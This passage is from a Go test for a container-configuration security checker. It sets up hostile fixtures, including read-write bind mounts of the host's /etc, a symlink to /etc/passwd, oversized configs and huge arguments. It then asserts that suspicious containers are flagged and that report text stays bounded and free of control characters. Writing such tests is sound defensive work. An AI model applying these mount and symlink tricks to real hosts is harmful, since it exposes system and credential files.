	fs.File(dir+"a5/config.v2.json", strings.Repeat(" ", maxConfig+1), 0o600)
	var mp []string
	for i := 0; i < 3000; i++ {
		mp = append(mp, `"/m`+strconv.Itoa(i)+`":{"Source":"/etc","Destination":"/m`+strconv.Itoa(i)+`","RW":true,"Type":"bind"}`)
	}
	fs.File(dir+"a6/config.v2.json", `{"Name":"/many","Path":"sleep","Args":["`+strings.Repeat("x", 300000)+`"],"MountPoints":{`+strings.Join(mp, ",")+`}}`, 0o600)
	fs.Symlink("/etc/passwd", dir+"a7")
	ctx := fs.Context()
	got := checktest.Run(t, Check{}, ctx)
	checktest.Want(t, got, check.Suspicious, "container:evil")
	many := checktest.Want(t, got, check.Review, "container:many")
	if len(many.Reason) > 1500 || len(many.Title) > 300 {
		t.Errorf("unbounded text: title %d bytes, reason %d bytes", len(many.Title), len(many.Reason))
	}
	if len(got) != 2 {
		t.Errorf("want 2 findings, got\n%s", checktest.Dump(got))
	}
	for _, f := range got {
		texts := []string{f.Key, f.Title, f.Reason, f.Benign}
		for _, v := range f.Evidence {
			texts = append(texts, v)
		}
		for _, s := range texts {
			if strings.ContainsAny(s, "\x1b\n\r\x07") {
				t.Errorf("%s: control character in %q", f.Key, s)
			}
		}
	}
	if n := strings.Join(ctx.Notes(), "\n"); !strings.Contains(n, "3 containers could not be read") {
		t.Errorf("notes = %q", n)
	}
}
